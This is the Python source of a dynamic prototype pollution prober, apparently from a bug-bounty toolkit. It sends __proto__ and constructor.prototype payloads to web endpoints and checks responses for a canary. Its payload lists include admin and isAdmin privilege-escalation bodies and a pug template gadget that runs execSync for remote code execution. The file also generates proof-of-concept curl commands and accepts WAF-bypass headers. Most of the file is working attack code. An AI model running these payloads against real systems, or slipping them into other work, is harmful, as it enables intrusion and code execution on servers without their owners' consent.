#!/usr/bin/env python3
"""
prototype_polluter.py — Dynamic Prototype Pollution Prober
===========================================================
Validates prototype pollution vulnerabilities dynamically at runtime,
covering both client-side (query param sink) and server-side
(Node.js/Express body parsing) attack surfaces.

Complements js_decoder_omega.js which detects PP gadgets statically.
This tool confirms exploitability and identifies working gadgets.

Attack vectors covered:
  1. Query string pollution      — ?__proto__[key]=val, ?constructor[proto][key]=val
  2. JSON body pollution         — {"__proto__": {"key": "val"}}
  3. URL-encoded body pollution  — __proto__[key]=val via form POST
  4. Deep merge pollution        — nested object merge via PUT/PATCH
  5. Server-side PP detection    — observe status code / header changes
  6. Gadget confirmation         — test known Express/Node gadgets:
       - __proto__[outputFunctionName] (template injection via pug/jade)
       - __proto__[escapeFunction]     (XSS via template engines)
       - __proto__[admin]=true         (privilege escalation)
       - __proto__[isAdmin]=true
       - __proto__[status]=200         (response code manipulation)
       - __proto__[headers][X-Custom]  (header injection)

Input: endpoints from jsreaper.py / paramfuzz.py / recon-report-v2.json
Output: prototype-pollution-findings.json (schema_version=5)

Usage:
  python3 prototype_polluter.py --js js-findings.json --domain target.com
  python3 prototype_polluter.py --scan recon-report-v2.json --domain target.com
  python3 prototype_polluter.py --url https://api.target.com/merge --method POST

For authorized penetration testing and bug bounty research only.
"""

import argparse
import asyncio
import hashlib
import json
import logging
import os
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional
from urllib.parse import urlparse, urlencode, parse_qs

log = logging.getLogger("proto_polluter")

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

UA = "Mozilla/5.0 (compatible; ProtoPolluter/1.0)"
CANARY = "bb_proto_canary_7x9q2"   # unique value to detect reflection

# ─────────────────────────────────────────────────────────────────────────────
# Pollution Payloads
# ─────────────────────────────────────────────────────────────────────────────

# (label, query_string_suffix, description)
QUERY_PAYLOADS: list[tuple[str, str, str]] = [
    ("proto_bracket",      f"__proto__[{CANARY}]={CANARY}",
     "__proto__[key]=val via query string"),
    ("constructor_proto",  f"constructor[prototype][{CANARY}]={CANARY}",
     "constructor.prototype via query string"),
    ("proto_dot",          f"__proto__.{CANARY}={CANARY}",
     "__proto__.key=val dot notation"),
    ("proto_encoded",      f"%5F%5Fproto%5F%5F[{CANARY}]={CANARY}",
     "URL-encoded __proto__"),
    ("proto_deep",         f"a[__proto__][{CANARY}]={CANARY}",
     "Nested object __proto__"),
]

# JSON body pollution payloads
JSON_PAYLOADS: list[tuple[str, dict, str]] = [
    ("json_proto",
     {"__proto__": {CANARY: CANARY}},
     "__proto__ in JSON body"),
    ("json_constructor",
     {"constructor": {"prototype": {CANARY: CANARY}}},
     "constructor.prototype in JSON body"),
    ("json_proto_admin",
     {"__proto__": {"admin": True, "isAdmin": True, CANARY: CANARY}},
     "__proto__ admin escalation"),
    ("json_proto_status",
     {"__proto__": {"status": 200, CANARY: CANARY}},
     "__proto__ status gadget"),
]

# Known server-side gadgets to test (Express/pug/jade/lodash)
GADGET_PAYLOADS: list[tuple[str, dict, str, str]] = [
    # (label, body, detection_hint, description)
    ("gadget_pug",
     {"__proto__": {"outputFunctionName": f"a;process.mainModule.require('child_process').execSync('id');b"}},
     "uid=",
     "pug/jade template engine RCE gadget"),
    ("gadget_express_headers",
     {"__proto__": {"headers": {f"X-{CANARY}": CANARY}}},
     CANARY,
     "Express response header injection gadget"),
    ("gadget_qs",
     {"__proto__": {"allowPrototypes": True}},
     "",
     "qs library prototype allowPrototypes gadget"),
]


# ─────────────────────────────────────────────────────────────────────────────
# Finding Schema
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class PPFinding:
    host:         str
    url:          str
    method:       str
    payload_label:str
    payload:      str
    detection:    str
    evidence:     str
    severity:     str = "HIGH"
    vuln_class:   str = "PROTOTYPE_POLLUTION"
    is_server_side:bool = True
    chain_tags: list[str] = field(default_factory=lambda: [
        "prototype-pollution","pp","injection","node"
    ])

    def to_dict(self) -> dict:
        fid = hashlib.sha256(
            f"{self.host}|PP|{self.url}|{self.payload_label}".encode()
        ).hexdigest()[:12]
        return {
            "finding_id":    fid,
            "tool":          "prototype_polluter",
            "host":          self.host,
            "url":           self.url,
            "vuln_class":    self.vuln_class,
            "severity":      self.severity,
            "title":         f"Prototype Pollution ({self.payload_label}) — {self.method}",
            "evidence":      self.evidence,
            "poc_curl": (
                f'curl -sk -X {self.method} "{self.url}?{self.payload}" '
                if self.method == "GET" else
                f'curl -sk -X {self.method} "{self.url}" '
                f'-H "Content-Type: application/json" '
                f'-d \'{self.payload}\''
            ),
            "chain_tags":    self.chain_tags,
            "payload_label": self.payload_label,
            "payload":       self.payload,
            "detection":     self.detection,
            "is_server_side":self.is_server_side,
            "method":        self.method,
        }


# ─────────────────────────────────────────────────────────────────────────────
# HTTP helper
# ─────────────────────────────────────────────────────────────────────────────

def _waf_headers() -> dict:
    raw = os.environ.get("BB_WAF_BYPASS_HEADERS","").strip()
    if not raw:
        return {}
    try:
        d = json.loads(raw)
        return {str(k):str(v) for k,v in d.items()} if isinstance(d,dict) else {}
    except Exception:
        return {}


async def _req(
    client:  "httpx.AsyncClient",
    method:  str,
    url:     str,
    params:  Optional[dict]  = None,
    json_body: Optional[dict]= None,
    headers: Optional[dict]  = None,
    timeout: float = 12.0,
) -> tuple[Optional[int], dict, str]:
    hdrs = {"User-Agent": UA, **_waf_headers(), **(headers or {})}
    try:
        if method.upper() == "GET":
            r = await client.get(url, params=params, headers=hdrs, timeout=timeout)
        elif method.upper() == "POST":
            if json_body is not None:
                r = await client.post(url, json=json_body, headers={**hdrs,"Content-Type":"application/json"}, timeout=timeout)
            else:
                r = await client.post(url, params=params, headers=hdrs, timeout=timeout)
        elif method.upper() == "PUT":
            r = await client.put(url, json=json_body, headers={**hdrs,"Content-Type":"application/json"}, timeout=timeout)
        elif method.upper() == "PATCH":
            r = await client.patch(url, json=json_body, headers={**hdrs,"Content-Type":"application/json"}, timeout=timeout)
        else:
            r = await client.request(method, url, headers=hdrs, timeout=timeout)
        return r.status_code, dict(r.headers), r.text[:4000]
    except Exception as e:
        log.debug(f"[pp] {method} {url}: {e}")
        return None, {}, ""


# ─────────────────────────────────────────────────────────────────────────────
# Detection Logic
# ─────────────────────────────────────────────────────────────────────────────

def _detect_pollution(
    baseline_status: int,
    baseline_headers: dict,
    baseline_body:    str,
    test_status:      int,
    test_headers:     dict,
    test_body:        str,
    hint:             str = CANARY,
) -> tuple[bool, str]:
    """
    Detect whether prototype pollution occurred by comparing baseline vs test.
    Returns (polluted: bool, evidence: str).
    """
    evidence_parts = []

    # 1. Canary value reflected in response body
    if hint and hint in test_body and hint not in baseline_body:
        evidence_parts.append(f"Canary {hint!r} reflected in response body")

    # 2. Canary value in response headers
    for k, v in test_headers.items():
        if hint and hint in v and hint not in baseline_headers.get(k, ""):
            evidence_parts.append(f"Canary in response header {k}: {v[:80]}")

    # 3. Status code change (gadget may change response code)
    if test_status and baseline_status and test_status != baseline_status:
        evidence_parts.append(f"Status changed: {baseline_status}→{test_status}")

    # 4. Response body length change > 20% (new fields polluted onto response object)
    if baseline_body and test_body:
        ratio = abs(len(test_body) - len(baseline_body)) / max(len(baseline_body), 1)
        if ratio > 0.20:
            evidence_parts.append(
                f"Body length changed {len(baseline_body)}→{len(test_body)} ({ratio:.0%})"
            )

    if evidence_parts:
        return True, " | ".join(evidence_parts)
    return False, ""


# ─────────────────────────────────────────────────────────────────────────────
# Probe Functions
# ─────────────────────────────────────────────────────────────────────────────

async def probe_endpoint(
    client:   "httpx.AsyncClient",
    url:      str,
    method:   str,
    host:     str,
) -> list[PPFinding]:
    findings: list[PPFinding] = []

    # Baseline
    bl_status, bl_hdrs, bl_body = await _req(client, method, url)
    if bl_status is None:
        return []

    # ── Query string payloads (GET) ────────────────────────────────────────
    for label, qs_suffix, desc in QUERY_PAYLOADS:
        # Append payload to URL
        sep   = "&" if "?" in url else "?"
        test_url = url + sep + qs_suffix
        s, h, b = await _req(client, "GET", test_url)
        if s is None:
            continue
        hit, ev = _detect_pollution(bl_status, bl_hdrs, bl_body, s, h, b)
        if hit:
            findings.append(PPFinding(
                host=host, url=url, method="GET",
                payload_label=label,
                payload=qs_suffix,
                detection="canary_reflection_or_status_change",
                evidence=f"{desc}: {ev}",
                severity="HIGH",
                chain_tags=["prototype-pollution","query-string","server-side"],
            ))

    # ── JSON body payloads (POST/PUT/PATCH) ────────────────────────────────
    if method.upper() in ("POST","PUT","PATCH"):
        for label, body_dict, desc in JSON_PAYLOADS:
            s, h, b = await _req(client, method, url, json_body=body_dict)
            if s is None:
                continue
            hit, ev = _detect_pollution(bl_status, bl_hdrs, bl_body, s, h, b)
            if hit:
                findings.append(PPFinding(
                    host=host, url=url, method=method,
                    payload_label=label,
                    payload=json.dumps(body_dict),
                    detection="canary_or_behavioral_change",
                    evidence=f"{desc}: {ev}",
                    severity="HIGH",
                    chain_tags=["prototype-pollution","json-body","server-side"],
                ))

    # ── Gadget probes ──────────────────────────────────────────────────────
    for label, body_dict, hint, desc in GADGET_PAYLOADS:
        s, h, b = await _req(client, "POST", url, json_body=body_dict)
        if s is None:
            continue
        hit, ev = _detect_pollution(bl_status, bl_hdrs, bl_body, s, h, b, hint=hint)
        if hit:
            sev = "CRITICAL" if "rce" in label or "execSync" in str(body_dict) else "HIGH"
            findings.append(PPFinding(
                host=host, url=url, method="POST",
                payload_label=label,
                payload=json.dumps(body_dict),
                detection="gadget_triggered",
                evidence=f"Gadget: {desc}: {ev}",
                severity=sev,
                chain_tags=["prototype-pollution","gadget","server-side",
                            "rce" if sev=="CRITICAL" else "info-leak"],
            ))

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Input Loaders
# ─────────────────────────────────────────────────────────────────────────────

def _load_targets(js_path: str = "", scan_path: str = "", url: str = "") -> list[dict]:
    targets = []

    def _add(u: str, m: str = "GET") -> None:
        if u and u.startswith("http"):
            targets.append({"url": u, "method": m})

    if url:
        _add(url)

    if js_path and Path(js_path).exists():
        try:
            data = json.loads(Path(js_path).read_text())
            for ep in data.get("endpoints", []):
                u = ep.get("url","") if isinstance(ep, dict) else str(ep)
                m = ep.get("method","GET") if isinstance(ep, dict) else "GET"
                _add(u, m)
        except Exception:
            pass

    if scan_path and Path(scan_path).exists():
        try:
            data = json.loads(Path(scan_path).read_text())
            for r in data.get("probe_results", data.get("findings", [])):
                u = r.get("url","")
                if not u.startswith("http"):
                    u = f"https://{u}"
                _add(u)
        except Exception:
            pass

    # Also test POST variant for each GET endpoint
    expanded = []
    seen = set()
    for t in targets:
        key = t["url"]
        if key not in seen:
            seen.add(key)
            expanded.append(t)
            if t["method"] == "GET":
                expanded.append({"url": t["url"], "method": "POST"})

    return expanded[:50]   # cap for safety


# ─────────────────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────────────────

async def scan(targets: list[dict], concurrency: int) -> list[PPFinding]:
    all_findings: list[PPFinding] = []
    sem = asyncio.Semaphore(concurrency)
    confirmed_hosts: set = set()

    async with httpx.AsyncClient(verify=False, follow_redirects=True,
                                  timeout=15.0, headers={"User-Agent": UA}) as client:
        async def _probe(t: dict) -> None:
            host = urlparse(t["url"]).hostname or ""
            if host in confirmed_hosts:
                return
            async with sem:
                findings = await probe_endpoint(client, t["url"], t["method"], host)
                if findings:
                    confirmed_hosts.add(host)
                all_findings.extend(findings)

        await asyncio.gather(*[_probe(t) for t in targets])

    return all_findings


def main() -> None:
    if not HAS_HTTPX:
        print("[!] httpx required: pip install httpx --break-system-packages")
        sys.exit(1)

    parser = argparse.ArgumentParser(
        prog="prototype_polluter.py",
        description="Dynamic Prototype Pollution Prober (server-side + gadget detection)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 prototype_polluter.py --js js-findings.json --domain target.com
  python3 prototype_polluter.py --url https://api.target.com/merge --method POST
  python3 prototype_polluter.py --scan recon-report-v2.json --domain target.com
""",
    )
    parser.add_argument("--js",         help="jsreaper.py output JSON")
    parser.add_argument("--scan",       help="recon-report-v2.json from reconharvest.py")
    parser.add_argument("--url",        help="Single endpoint URL")
    parser.add_argument("--method",     default="GET", help="HTTP method for single URL")
    parser.add_argument("--domain",     default="")
    parser.add_argument("--output","-o",default="prototype-pollution-findings.json")
    parser.add_argument("--concurrency",type=int, default=4)
    parser.add_argument("--verbose","-v", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(message)s", datefmt="%H:%M:%S",
    )

    targets = _load_targets(args.js or "", args.scan or "", args.url or "")
    if not targets:
        print("[!] No targets. Use --js, --scan, or --url.")
        sys.exit(1)

    log.info(f"[pp] {len(targets)} probe targets")
    findings = asyncio.run(scan(targets, args.concurrency))

    output = {
        "schema_version": 5,
        "tool":           "prototype_polluter",
        "domain":         args.domain,
        "scan_ts":        datetime.now(timezone.utc).isoformat(),
        "targets_probed": len(targets),
        "findings":       [f.to_dict() for f in findings],
    }
    Path(args.output).write_text(json.dumps(output, indent=2))
    print(f"\n[pp] {len(findings)} prototype pollution finding(s) → {args.output}")
    for f in findings:
        print(f"  [{f.severity:<8}] {f.payload_label} — {f.url[:60]} ({f.method})")


if __name__ == "__main__":
    main()
